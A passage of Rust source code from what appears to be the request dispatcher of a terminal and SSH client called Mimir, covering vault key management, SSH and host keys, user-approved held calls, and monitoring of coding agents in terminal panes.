                    let answer = vault_changes::opened(&core_log, vault, change, unlock);
                    let answer = vault_changes::key_tried(&core_log, true, answer);
                    let log = core_log.log();
                    markers_after_opening(&markers, vault);
                    record_after_opening(record.as_deref(), vault, log.as_deref());
                    seals_after_opening(&seals, log.as_deref());
                    keep_ends(of_the_run.as_ref(), record.as_deref(), log.as_deref());
                    auto_lock_after_opening(store.as_deref(), &seals, &auto_lock);
                    record_local.after_opening(store.as_deref(), &seals);
                    answer
                });
                return;
            }
            Request::AddVaultKey {
                proof,
                name,
                pin,
                confirmed,
            } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let grant = Arc::clone(&self.key_grant);
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let change = if matches!(proof, VaultProof::Before {}) {
                        VaultChange::KeyAddedByKey
                    } else {
                        VaultChange::KeyAdded
                    };
                    let asked = NewKeyAsked {
                        proof: &proof,
                        name: &name,
                        pin: &pin,
                        confirmed,
                    };
                    let now = std::time::Instant::now();
                    // Adding a key writes the record of the ways anew from
                    // the head: made while they read "changed" or "lost",
                    // that is logged (`vault_ways_log`).
                    let act = crate::vault_ways_log::Act::KeyAdded;
                    let answer = crate::vault_ways_log::around(vault, &core_log, act, || {
                        let added = add_key(&memory, vault, key, &grant, &asked, now);
                        vault_changes::told(&core_log, change, either(added))
                    });
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), answer)
                });
                return;
            }
            Request::ProveForVaultKey {
                way,
                pin,
                confirmed,
            } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let grant = Arc::clone(&self.key_grant);
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let proof = VaultProof::Key {
                        way,
                        pin,
                        confirmed,
                    };
                    let proved = by_key::prove_for_a_key(&memory, vault, key, &grant, &proof);
                    vault_changes::key_tried(&core_log, true, either(proved))
                });
                return;
            }
            Request::ForgetVaultProof {} => {
                self.key_grant.forget();
                let _ = reply.send(Response::Done);
                return;
            }
            Request::SetMasterByKey {
                way,
                pin,
                confirmed,
                new,
            } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let record = self.record_store.clone();
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let asked = by_key::MasterAsked {
                        way: &way,
                        pin: &pin,
                        confirmed,
                        new: &new,
                    };
                    let set = || either(by_key::set_master_by_key(&memory, vault, key, &asked));
                    // Where the vault has a master password it gets a new
                    // key; where it has none, a way more.
                    let answer = if vault.is_some_and(by_key::has_a_master) {
                        with_new_key(vault, record.as_deref(), &core_log, || {
                            vault_changes::told(&core_log, VaultChange::MasterChangedByKey, set())
                        })
                    } else {
                        let act = crate::vault_ways_log::Act::KeyAdded;
                        crate::vault_ways_log::around(vault, &core_log, act, || {
                            vault_changes::told(&core_log, VaultChange::MasterSetByKey, set())
                        })
                    };
                    vault_changes::key_tried(&core_log, true, answer)
                });
                return;
            }
            Request::RemoveVaultWay { proof, way } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let record = self.record_store.clone();
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let answer = with_new_key(vault, record.as_deref(), &core_log, || {
                        let removed = remove_way(&memory, vault, key, &proof, &way);
                        vault_changes::told(&core_log, VaultChange::WayRemoved, either(removed))
                    });
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), answer)
                });
                return;
            }
            Request::KeepOnlyVaultWays { proof, drop, new } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let record = self.record_store.clone();
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let answer = with_new_key(vault, record.as_deref(), &core_log, || {
                        let kept = by_key::keep_only_ways(
                            &memory,
                            vault,
                            key,
                            &proof,
                            &drop,
                            new.as_ref(),
                        );
                        if kept.is_ok() {
                            // One line for the act, and one for each way
                            // that went, as for a way removed alone. No name
                            // and no id: the log never has those.
                            vault_changes::happened(&core_log, VaultChange::KeptOnly);
                            let gone: std::collections::BTreeSet<&String> = drop.iter().collect();
                            for _ in gone {
                                vault_changes::happened(&core_log, VaultChange::WayRemoved);
                            }
                        }
                        either(kept)
                    });
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), answer)
                });
                return;
            }
            Request::ChangeMasterPassword { old, new } => {
                let vault = self.vault.clone();
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let record = self.record_store.clone();
                answer_later(reply, move || {
                    // A new key of the vault reads every secret into this
                    // memory to seal it again.
                    if let Err(refused) = memory.lets_open() {
                        return refused;
                    }
                    // The old master password is the proof here, and the
                    // vault checks it before it looks at the new one.
                    let change = |vault: &Vault| -> Result<(), VaultFailure> {
                        // What the hardware keys answered for the new key
                        // of a vault of format 3; given back if no new key
                        // is made.
                        let answers = vault.take_answers();
                        let changed =
                            vault.change_master_password(&secret(&old), &secret(&new), &answers);
                        if changed.is_err() {
                            vault.give_back_answers(answers);
                        }
                        Ok(changed?)
                    };
                    with_new_key(vault.as_deref(), record.as_deref(), &core_log, || {
                        let answer = with_vault(vault.as_deref(), change);
                        vault_changes::told(&core_log, VaultChange::MasterChanged, answer)
                    })
                });
                return;
            }
            Request::VaultHealth {} => {
                let (vault, record) = (self.vault.clone(), self.record_store.clone());
                answer_later(reply, move || {
                    let mut answer = vault_health(vault.as_deref());
                    // Whether the record waits for the user to make its key
                    // anew: said here, where the page asks how the vault
                    // stands.
                    if let Response::VaultHealth { health } = &mut answer {
                        health.record_orphaned = record.as_deref().is_some_and(|record| {
                            record.key_is_orphaned() || record.anew_unfinished()
                        });
                        health.record_set_aside = record
                            .as_deref()
                            .map_or(0, RecordStore::isolation_set_aside);
                    }
                    answer
                });
                return;
            }
            Request::AnswerForNewVaultKey {
                way,
                pin,
                confirmed,
            } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let answered = answer_for_new_key(&memory, vault, key, &way, &pin, confirmed);
                    vault_changes::key_tried(&core_log, true, either(answered))
                });
                return;
            }
            Request::TakeOverVault { proof } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                let record = self.record_store.clone();
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let answer = with_new_key(vault, record.as_deref(), &core_log, || {
                        let taken = take_over_vault(&memory, vault, key, &proof);
                        vault_changes::told(&core_log, VaultChange::TakenOver, either(taken))
                    });
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), answer)
                });
                return;
            }
            Request::DeleteVault { proof, name } => {
                if let Some(refused) = self.vault_end_refused() {
                    let _ = reply.send(refused);
                    return;
                }
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let seals = self.profiles.seals().clone();
                let record = self.record_store.clone();
                let markers = self.vault_markers.clone();
                let store = self.data_store.clone();
                let lock_teller = self.lock_teller.clone();
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    // Asked before anything is noted or changed: in a run
                    // whose vault is shut no proof is taken, so nothing
                    // may be written as if the vault were about to end.
                    if let Err(refused) = memory.lets_open() {
                        return refused;
                    }
                    // What counts for nothing under its seals now goes on
                    // waiting for the user's confirmation without the
                    // vault (the class of finding N6 of the fourth review).
                    // Locked, that is every entry.
                    let waiting = store
                        .as_ref()
                        .and_then(|store| Some((store.clone(), seals.before_end(store)?)));
                    if store.is_some() && waiting.is_none() {
                        return error(
                            ErrorCode::Unavailable,
                            "the stored entries could not be read, so nothing was changed",
                        );
                    }
                    // From the next start on no entry that gives a right
                    // counts before the user's word in that run. Noted
                    // before the vault goes; while it is there the notes
                    // say nothing (finding P9 of the fifth review).
                    let noted = markers.leave_ended().is_ok()
                        && store.as_ref().is_none_or(|store| seals.note_end(store));
                    if !noted {
                        seals.end_not_done();
                        return error(
                            ErrorCode::Unavailable,
                            "that the vault ends could not be noted, so nothing was changed",
                        );
                    }
                    // Deleting locks the vault first, at the user's word.
                    let delete = || delete_vault(&memory, vault, key, &seals, &proof, &name);
                    let done = match &lock_teller {
                        Some(teller) => teller.because(VaultLockReason::Asked, delete),
                        None => delete(),
                    };
                    // The user ended the vault: from now on there is none,
                    // and entries count as stored, as at a start without
                    // one. A vault that vanishes otherwise stays "gone".
                    // The record is plain again; its key beside it and its
                    // sealed entries go (nothing opens them now), so that
                    // the next start does not take them for a vault.
                    if done.is_ok() {
                        if let Some((store, before)) = waiting {
                            let _ = seals.end_with(&store, before);
                        }
                        // The markers go with the vault (finding H5): the
                        // next start does not ask after it. One that
                        // cannot be removed makes the next start ask; the
                        // user answers it there. Only once what was
                        // restricted stands beside the vault: a start after a
                        // break before that finds a missing vault, and the
                        // strictest, also where the draft of the end was
                        // tampered with (finding H1 of the review of
                        // `ea61f7d0`). Where it could not be written they stay
                        // for that start. And before a new vault can be set
                        // up, whose markers these would be.
                        seals.vault_ended_with(|| {
                            let _ = markers.remove();
                        });
                        if let Some(record) = record.as_deref() {
                            let _ = record.vault_ended();
                        }
                    } else {
                        seals.end_not_done();
                    }
                    let answer = vault_changes::told(&core_log, VaultChange::Deleted, either(done));
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), answer)
                });
                return;
            }
            Request::ConfirmVaultGone {} => {
                if let Some(refused) = self.vault_end_refused() {
                    let _ = reply.send(refused);
                    return;
                }
                let vault = self.vault.clone();
                let (seen, markers) = (self.vault_seen.clone(), self.vault_markers.clone());
                let (seals, record) = (self.profiles.seals().clone(), self.record_store.clone());
                let log = self.core_log.log();
                let store = self.data_store.clone();
                answer_later(reply, move || {
                    confirm_vault_gone(
                        vault.as_deref(),
                        &seen,
                        &markers,
                        &seals,
                        record.as_deref(),
                        log.as_deref(),
                        store.as_ref(),
                    )
                });
                return;
            }
            Request::ExportVault {
                proof,
                file,
                passphrase,
            } => {
                let (vault, key) = (self.vault.clone(), self.key.clone());
                let (memory, core_log) = (self.memory.clone(), self.core_log.clone());
                answer_later(reply, move || {
                    let (vault, key) = (vault.as_deref(), key.as_deref());
                    let log = core_log.log();
                    let exported = either(export_vault(
                        &memory,
                        vault,
                        key,
                        log.as_deref(),
                        &proof,
                        &file,
                        &passphrase,
                    ));
                    vault_changes::key_tried(&core_log, is_key_proof(&proof), exported)
                });
                return;
            }
            Request::ReadVaultExport { file, passphrase } => {
                let vault = self.vault.clone();
                answer_later(reply, move || {
                    either(read_vault_export(vault.as_deref(), &file, &passphrase))
                });
                return;
            }
            Request::ImportVault {
                file,
                passphrase,
                replace,
            } => {
                let vault = self.vault.clone();
                let log = self.core_log.log();
                answer_later(reply, move || {
                    let (vault, log) = (vault.as_deref(), log.as_deref());
                    either(import_vault(vault, log, &file, &passphrase, &replace))
                });
                return;
            }
            Request::ImportGoProfiles {} => {
                let profiles = self.profiles.clone();
                let file = self.go_profiles.clone();
                answer_later(reply, move || {
                    import_go_profiles(&profiles, file.as_deref())
                });
                return;
            }
            Request::CopyProductionProfiles {} => {
                let profiles = self.profiles.clone();
                let from = self.options.production_data.clone();
                answer_later(reply, move || {
                    copy_production_profiles(&profiles, from.as_deref())
                });
                return;
            }
            Request::ImportGoKnownHosts {} => {
                let old = self.options.go_known_hosts.clone();
                let client = self.options.ssh.clone();
                let home = self.options.home.clone();
                let seals = self.profiles.seals().clone();
                answer_later(reply, move || {
                    import_go_known_hosts(old.as_deref(), client.as_ref(), home.as_deref(), &seals)
                });
                return;
            }
            // The known hosts, and a host key that has changed
            // (`crate::host_keys`): for the window alone, no tool leads
            // here.
            Request::KnownHosts {} => {
                let profiles = self.profiles.clone();
                let client = self.options.ssh.clone();
                let home = self.options.home.clone();
                answer_later(reply, move || {
                    let places: Vec<host_keys::Place> = match profiles.list() {
                        Response::Profiles { profiles, .. } => {
                            profiles.iter().flat_map(host_keys::places_of).collect()
                        }
                        _ => Vec::new(),
                    };
                    host_keys::view(client.as_ref(), home.as_deref(), places, profiles.seals())
                });
                return;
            }
            Request::ConfirmKnownHosts { digest } => {
                let client = self.options.ssh.clone();
                let seals = self.profiles.seals().clone();
                let Some(log) = self.key_log() else {
                    let _ = reply.send(no_key_log());
                    return;
                };
                answer_later(reply, move || {
                    host_keys::confirm(client.as_ref(), &seals, &digest, &log)
                });
                return;
            }
            Request::ChangedHostKey { pane } => {
                let Some(host) = self.pane_hosts.get(&pane).cloned() else {
                    let _ = reply.send(unknown(pane));
                    return;
                };
                let client = self.options.ssh.clone();
                let home = self.options.home.clone();
                answer_later(reply, move || match (client, host.changed_key()) {
                    (Some(client), Some(changed)) => {
                        host_keys::changed(&client, home.as_deref(), &host.places(), &changed)
                    }
                    _ => no_changed_key(),
                });
                return;
            }
            Request::RemoveHostKey {
                pane,
                line,
                old,
                sent,
                typed,
            } => {
                let Some(host) = self.pane_hosts.get(&pane).cloned() else {
                    let _ = reply.send(unknown(pane));
                    return;
                };
                let client = self.options.ssh.clone();
                let seals = self.profiles.seals().clone();
                let Some(log) = self.key_log() else {
                    let _ = reply.send(no_key_log());
                    return;
                };
                answer_later(reply, move || match (client, host.changed_key()) {
                    (Some(client), Some(changed)) => {
                        let removal = host_keys::Removal {
                            line,
                            old,
                            sent,
                            typed,
                        };
                        host_keys::remove(
                            &client,
                            &host.places(),
                            &changed,
                            &removal,
                            host.profile_id(),
                            (&log, &seals),
                        )
                    }
                    _ => no_changed_key(),
                });
                return;
            }
            Request::ListKeys {} => {
                let directory = self.ssh_directory.clone();
                answer_later(reply, move || Response::Keys {
                    keys: directory
                        .map(|directory| crate::ssh_profile::list_keys(&directory))
                        .unwrap_or_default(),
                });
                return;
            }
            // The SSH keys of Mimir (`docs/SPEC.md`, "SSH-Schlüssel"): for
            // the window alone, no tool leads here.
            Request::ListSshKeys {} => {
                let (store, vault) = (self.data_store.clone(), self.vault.clone());
                let seals = self.profiles.seals().clone();
                answer_later(reply, move || {
                    let Some(store) = store else {
                        return no_data();
                    };
                    // Each entry held against the vault: only a key that is
                    // the vault's has a command (`crate::key_vouch`).
                    match crate::key_vouch::listed(&store, vault.as_deref(), &seals) {
                        Ok(keys) => Response::SshKeys { keys },
                        Err(failure) => ssh_key_refusal(failure),
                    }
                });
                return;
            }
            Request::MakeVaultSshKey { name } => {
                let (store, vault, log) =
                    (self.data_store.clone(), self.vault.clone(), self.key_log());
                let seals = self.profiles.seals().clone();
                answer_later(reply, move || {
                    let Some(store) = store else {
                        return no_data();
                    };
                    let Some(vault) = vault else {
                        return no_vault();
                    };
                    let Some(log) = log else {
                        return no_key_log();
                    };
                    let keys = KeyStore::new(&store);
                    let made = match keys.create_vault_key(&name, &*vault) {
                        Ok(made) => made,
                        Err(failure) => return ssh_key_refusal(failure),
                    };
                    // Held against the vault like every other key, and
                    // sealed; one that is not the vault's is taken back.
                    let Some(key) = crate::key_vouch::made(&made, &vault, &seals) else {
                        let _ = keys.delete(&made.id, &*vault);
                        return error(
                            ErrorCode::Unavailable,
                            "the key was made but is not the key in the vault; it was taken back",
                        );
                    };
                    // Written down, or taken back.
                    if !crate::key_login::record_key_event_now(&log, "ssh_key_made", &made.id) {
                        let _ = keys.delete(&made.id, &*vault);
                        seals.dropped(crate::ssh_keys::KIND, &made.id);
                        return no_key_log();
                    }
                    Response::SshKeyMade { key: Box::new(key) }
                });
                return;
            }
            Request::MakeHardwareSshKey {
                name,
                verify_required,
                columns,
                rows,
            } => {
                self.make_hardware_key(&name, verify_required, columns, rows, reply);
                return;
            }
            Request::DeleteSshKey { id } => {
                let (store, vault, log) =
                    (self.data_store.clone(), self.vault.clone(), self.key_log());
                let seals = self.profiles.seals().clone();
                answer_later(reply, move || {
                    let Some(store) = store else {
                        return no_data();
                    };
                    let Some(vault) = vault else {
                        return no_vault();
                    };
                    let Some(log) = log else {
                        return no_key_log();
                    };
                    let keys = KeyStore::new(&store);
                    if keys.get(&id).is_err() {
                        // Gone already, or never there: nothing to write
                        // down and nothing to delete.
                        return Response::Done;
                    }
                    // In the log before it goes.
                    let deleted = Intent::new(UsersChange::SshKeyDeleted)
                        .of_key(&id)
                        .carry_out(&*log, || keys.delete(&id, &*vault));
                    match deleted {
                        Err(_) => no_key_log(),
                        Ok(Ok(_)) => {
                            // Its seal goes with it, now or at the next
                            // opening: a copy put back is no key.
                            seals.dropped(crate::ssh_keys::KIND, &id);
                            Response::Done
                        }
                        Ok(Err(failure)) => ssh_key_refusal(failure),
                    }
                });
                return;
            }
            Request::Agent { pane, known } => {
                if !self.panes.contains_key(&pane) {
                    let _ = reply.send(unknown(pane));
                    return;
                }
                // The host of the pane, and where on it the first process
                // of the pane is found. The host is asked beside the
                // sessions; nothing here makes a connection. The panel
                // asks whatever the profile says about looking for agents:
                // the user looks at it.
                let asked = self.agent_root(pane);
                // The session file a hook of the agent named, if one did,
                // and what its hooks told it does: that comes first.
                let kept = self.hook_states.get(&pane);
                let hooked = kept.and_then(|kept| kept.transcript.clone());
                let told = kept.and_then(|kept| Some((kept.agent, kept.state?)));
                // What the last round found here, and the end of the
                // session that was read before: the host is asked for
                // what is new only.
                let about = self.agent_about(pane);
                tokio::spawn(async move {
                    let response = match asked {
                        Some((host, root)) => agent::with_hook_state(
                            agent::report_with(host.as_ref(), root, known, hooked, about).await,
                            told,
                        ),
                        // A pane on a host whose shell has no mark and that
                        // has no session, or one whose program has ended:
                        // Mimir cannot say what runs below it.
                        None => error(
                            ErrorCode::Unavailable,
                            "what runs in this pane cannot be told",
                        ),
                    };
                    let _ = reply.send(response);
                });
                return;
            }
            Request::PaneRemote { pane } => {
                if !self.panes.contains_key(&pane) {
                    let _ = reply.send(unknown(pane));
                    return;
                }
                // The host of the pane, as for the agent: asked beside
                // the sessions, with a connection that stands and never
                // with a new one.
                let asked = self.agent_root(pane);
                tokio::spawn(async move {
                    let response = match asked {
                        Some((host, root)) => agent::remote(host.as_ref(), root).await,
                        // No first process that Mimir knows: no directory,
                        // no remote.
                        None => Response::PaneRemote { remote: None },
                    };
                    let _ = reply.send(response);
                });
                return;
            }
            Request::ShellWaits { pane } => {
                if !self.panes.contains_key(&pane) {
                    let _ = reply.send(unknown(pane));
                    return;
                }
                // The host of the pane, as for the remote: asked beside the
                // sessions, never with a new connection. On a host the
                // shell of a pane without a session is found by its mark.
                let asked = self.agent_root(pane);
                tokio::spawn(async move {
                    let response = match asked {
                        Some((host, root)) => agent::shell_waits(host.as_ref(), root).await,
                        None => Response::ShellWaits { waits: None },
                    };
                    let _ = reply.send(response);
                });
                return;
            }
            Request::AgentInFront { pane } => {
                self.agent_in_front(pane, reply);
                return;
            }
            Request::TalkTo { pane, text, enter } => {
                // Asked over the wire: there is nobody who could end it.
                let permit = TalkPermit::new();
                self.talk_to(
                    talk_to::Wanted {
                        pane,
                        text,
                        enter,
                        permit,
                    },
                    reply,
                );
                return;
            }
            Request::ShellPlace { pane } => {
                self.shell_place(pane, reply);
                return;
            }
            Request::PaneOfProcess { pid } => {
                // As the question about isolated panes: Mimir's alone.
                if stamp.is_client() {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "in which pane a process runs is asked by Mimir alone",
                    ));
                    return;
                }
                self.pane_of_process(pid, reply);
                return;
            }
            Request::HeldCalls {} => {
                // The text of the calls of every pane, isolated ones too:
                // the window's, and through the gate what a client may see.
                if stamp.is_client() {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "which calls are held is asked by Mimir alone",
                    ));
                    return;
                }
                let calls = self.held_calls();
                let _ = reply.send(Response::HeldCalls { calls });
                return;
            }
            Request::AnswerHeld {
                question,
                yes,
                by_client,
                named_pane,
                client_pane,
            } => {
                // Only the window says who answers: the user in it, or a
                // client the gate let through.
                if stamp.is_client() {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "a held call is answered through Mimir alone",
                    ));
                    return;
                }
                let source = if by_client {
                    held_calls::Source::Client {
                        own_pane: client_pane,
                    }
                } else {
                    held_calls::Source::User
                };
                let (outcome, written) = self.answer_held(question, named_pane, yes, source);
                match written {
                    // "Answered" is said once the entry of the answer is in
                    // the log, and not in the core's own turn.
                    Some(written) => {
                        tokio::spawn(async move {
                            let outcome = held_calls::written_outcome(written).await;
                            let _ = reply.send(Response::HeldAnswered { outcome });
                        });
                    }
                    None => {
                        let _ = reply.send(Response::HeldAnswered { outcome });
                    }
                }
                return;
            }
            Request::TmuxOffer { pane } => {
                self.offer_tmux(pane, reply);
                return;
            }
            Request::InstallTmux { pane } => {
                self.install_tmux(pane, reply);
                return;
            }
            Request::Agents {} => {
                self.ask_about_agents(reply);
                return;
            }
            Request::PaneBranches {} => {
                // The same panes on the same hosts as the question about
                // the agents: on an SSH host only by the user's wish, and
                // never with a new connection.
                let hosts = self.agent_questions();
                tokio::spawn(async move {
                    let branches = agent::branches(hosts, BRANCH_PATIENCE).await;
                    let _ = reply.send(Response::PaneBranches { branches });
                });
                return;
            }
            Request::PaneForegrounds {} => {
                // The same panes on the same hosts as the branches.
                let hosts = self.agent_questions();
                tokio::spawn(async move {
                    let foregrounds = agent::foregrounds(hosts, BRANCH_PATIENCE).await;
                    let _ = reply.send(Response::PaneForegrounds { foregrounds });
                });
                return;
            }
            Request::PaneLoads {} => {
                // Each host once for all of its panes, the same hosts as
                // for the branches.
                let hosts = self.load_questions();
                tokio::spawn(async move {
                    let loads = crate::host_load::loads(hosts, BRANCH_PATIENCE).await;
                    let _ = reply.send(Response::PaneLoads { loads });
                });
                return;
            }
            Request::ListHostHooks {} => {
                let mut hosts: Vec<(String, bool, bool, Arc<SshHost>)> = self
                    .ssh_hosts
                    .iter()
                    .map(|(id, (profile, host))| {
                        (
                            id.clone(),
                            profile.hooks_declined,
                            profile.looks_for_agents(),
                            Arc::clone(host),
                        )
                    })
                    .collect();
                hosts.sort_by(|one, other| one.0.cmp(&other.0));
                tokio::spawn(async move {
                    let mut listed = Vec::with_capacity(hosts.len());
                    for (profile, declined, agents, host) in hosts {
                        let connected = host.connected().await;
                        let switched_on = host.hooks_wanted();
                        // Whether the forwarded socket is still there, now
                        // and then: one that went is told, not assumed.
                        if connected && switched_on {
                            host.check_hooks_socket().await;
                        }
                        let state = host.hooks_state();
                        listed.push(HostHooks {
                            profile,
                            switched_on,
                            declined,
                            connected,
                            active: connected && switched_on && state.active(),
                            forward: state.forward,
                            sender: state.sender.map(|sender| sender.kind),
                            dropped: state.dropped,
                            lines: state.lines,
                            forwards_agent: agents && host.forwards_agent().await,
                        });
                    }
                    let _ = reply.send(Response::HostHooksList { hosts: listed });
                });
                return;
            }
            Request::HostHooksFile { profile } => {
                let host = match self.host_of(&profile) {
                    Ok(host) => host,
                    Err(refused) => {
                        let _ = reply.send(refused);
                        return;
                    }
                };
                tokio::spawn(async move {
                    let response = match read_on_host(&host).await {
                        Ok((settings, sender)) => {
                            let sender = sender.as_ref();
                            let file = remote_hooks::settings_file(&profile, &settings, sender);
                            Response::HostHooksFile {
                                file: Box::new(file),
                            }
                        }
                        Err(refused) => refused,
                    };
                    let _ = reply.send(response);
                });
                return;
            }
            Request::PlanHostHooks { profile, change } => {
                let host = match self.host_of(&profile) {
                    Ok(host) => host,
                    Err(refused) => {
                        let _ = reply.send(refused);
                        return;
                    }
                };
                let back = self.back.clone();
                tokio::spawn(async move {
                    let made = make_plan(&host, &profile, change).await;
                    let planned = match made {
                        Ok(planned) => planned,
                        Err(refused) => {
                            let _ = reply.send(refused);
                            return;
                        }
                    };
                    // The core keeps it: the yes carries out this plan and
                    // nothing else.
                    match back.upgrade() {
                        Some(back) => {
                            let made = Envelope::PlanMade {
                                planned: Box::new(planned),
                                reply,
                            };
                            let _ = back.send(made).await;
                        }
                        None => {
                            let _ = reply.send(stopped());
                        }
                    }
                });
                return;
            }
            Request::ApplyHostHooks { profile, plan } => {
                self.apply_host_hooks(profile, &plan, reply);
                return;
            }
            Request::ListChecks {} => {
                let mut hosts: Vec<(String, bool, Arc<SshHost>)> = self
                    .ssh_hosts
                    .iter()
                    .map(|(id, (profile, host))| {
                        (id.clone(), profile.looks_for_agents(), Arc::clone(host))
                    })
                    .collect();
                hosts.sort_by(|one, other| one.0.cmp(&other.0));
                let mut panes: Vec<PaneChecks> = self.check_counts.values().cloned().collect();
                panes.sort_by_key(|seen| seen.pane);
                tokio::spawn(async move {
                    let mut listed = Vec::with_capacity(hosts.len());
                    for (profile, agents, host) in hosts {
                        let connected = host.connected().await;
                        // What stands on the host is read again now and
                        // then, away from this answer: the next one has it
                        // (finding H1 of the audit of 25 December 2026). A
                        // host that is no place for agents and reports no
                        // hooks is never read for this.
                        if connected && (agents || host.hooks_wanted()) {
                            let again = Arc::clone(&host);
                            tokio::spawn(async move { again.look_again().await });
                        }
                        let state = host.hooks_state();
                        let switched_on = host.hooks_wanted() && host.check_wanted();
                        // A `timeout` that fails as the shell around the
                        // checker runs it makes every checked call ask:
                        // that is not "checking on" (finding N11 of the
                        // fourth review).
                        let reaches = connected
                            && state.forward == HostHooksForward::Up
                            && state.socket.is_some()
                            && state.checker.is_some()
                            && !state.deadline_refused;
                        let problem = match state.forward {
                            HostHooksForward::Failed { problem } => Some(problem),
                            _ if state.deadline_refused && state.checker.is_some() => {
                                Some(mimir_proto::HostHooksProblem::DeadlineRefused)
                            }
                            _ => None,
                        };
                        listed.push(HostChecking {
                            profile,
                            state: match (switched_on, reaches) {
                                (false, _) => CheckState::Off,
                                (true, true) => CheckState::On,
                                (true, false) => CheckState::Unreachable,
                            },
                            problem: problem.filter(|_| switched_on && !reaches),
                            connected,
                            checker: state.checker.map(|checker| checker.kind),
                            agents: host.agents(),
                            mode: host.hook_mode(),
                            entry: host.check_entry().await,
                            standing: host.standing().await,
                        });
                    }
                    let _ = reply.send(Response::Checks {
                        hosts: listed,
                        panes,
                    });
                });
                return;
            }
            request @ (Request::ReadRecord { .. }
            | Request::DeleteRecord { .. }
            | Request::SealRecord { .. }
            | Request::RecordStatus {}
            | Request::SealPlainRecord {}
            | Request::RemovePlainRecord {}
            | Request::SetLocalRecordLevel { .. }) => {
                self.record_request(request, reply);
                return;
            }
            Request::FromIsolatedPane { pid } => {
                // Mimir's own look at who connects asks this, and nobody
                // else: refused by who asks, whatever let the request
                // through (finding IK3-9 of the third review).
                if stamp.is_client() {
                    let _ = reply.send(error(
                        ErrorCode::Invalid,
                        "whether a process runs in an isolated pane is asked by Mimir alone",
                    ));
                    return;
                }
                self.is_process_of_isolated_pane(pid, reply);
                return;
            }
            Request::KeepIsolation { pane, isolated } => {
                self.pane_isolated(pane, isolated);
                let Some(session) = self.remote_sessions.get(&pane).cloned() else {
                    let _ = reply.send(Response::Done);
                    return;
                };
                let remembered = self.host_sessions.clone();
                let turn = remembered.turn();
                answer_later(reply, move || {
                    remembered.keep_isolation(&session, isolated, turn);
                    Response::Done
                });
                return;
            }
            Request::ListPanes {} => {
                let mut panes: Vec<PaneId> = self.panes.keys().copied().collect();
                // Ids are given in the order of opening.
                panes.sort_unstable();
                let _ = reply.send(Response::Panes { panes });
                return;
            }
        };
        match self.panes.get(&pane) {
            Some(handle) => handle.send(command),
            None => command.reply(unknown(pane)),
        }
    }

    /// Takes a pane out of everything the core knows of it and gives back
    /// its handle, to be closed; `None` for a pane that is not there.
    fn forget_pane(&mut self, pane: PaneId) -> Option<PaneHandle> {
        self.typed_into.forget(pane);
        self.runtimes.forget(pane);
        self.sessions.remove(&pane);
        self.pane_made.remove(&pane);
        self.remote_sessions.remove(&pane);
        self.way_questions.remove(&pane);
        self.pane_marks.remove(&pane);
        self.local_marks.remove(&pane);
        self.adopted_marks.remove(&pane);
        self.hook_states.remove(&pane);
        // Nobody answers for a pane that is gone: what its agent had held
        // ends, and the hook is told no.
        self.end_held_of(pane);
        self.terminal.forget(pane);
        self.check_counts.remove(&pane);
        self.processes.remove(&pane);
        self.pane_hosts.remove(&pane);
        // Nothing of the agent of a pane outlives the pane.
        self.agent_states.remove(&pane);
        self.last_agents.remove(&pane);
        self.pane_gone(pane);
        self.panes.remove(&pane)
    }

    /// Answers which panes have an agent and what each agent does, with
    /// one round over all hosts, away from the core.
    ///
    /// Only one round runs at a time. Who asks while one is under way
    /// gets the answer of that round when it is done, and beyond
    /// [`AGENT_ASKERS`] of them is told that the core is busy.
    fn ask_about_agents(&mut self, reply: oneshot::Sender<Response>) {
        if let Some(askers) = &mut self.agent_askers {
            if askers.len() < AGENT_ASKERS {
                askers.push(reply);
            } else {
                let _ = reply.send(error(
                    ErrorCode::Busy,
                    "too many wait for what the agents do already",
                ));
            }
            return;
        }
        let hosts = self.agent_questions();
        self.agent_askers = Some(vec![reply]);
        let patience = self.options.agent_patience;
        let back = self.back.clone();
        // The questions to hosts that were too slow for a round before go
        // on beside this one ([`agent::rounds`]).
        let turns = self.round_begins();
        tokio::spawn(async move {
            // The round runs in a task of its own, so that the core hears
            // of it even if it dies: nobody is left waiting for it, and
            // the next round can start.
            let round = async move { agent::rounds::asked(hosts, patience, &turns).await };
            let found = tokio::spawn(round).await.ok();
            if let Some(back) = back.upgrade() {
                let _ = back.send(Envelope::AgentsFound(found)).await;
            }
        });
    }

    /// What a round asks: the panes of each host, with where the first
    /// process of each is found and what was read of its agent's session
    /// before.
    ///
    /// Every pane on this machine is asked about. A pane on an SSH host
    /// only if the profile of that host says so (`agent_host`): this
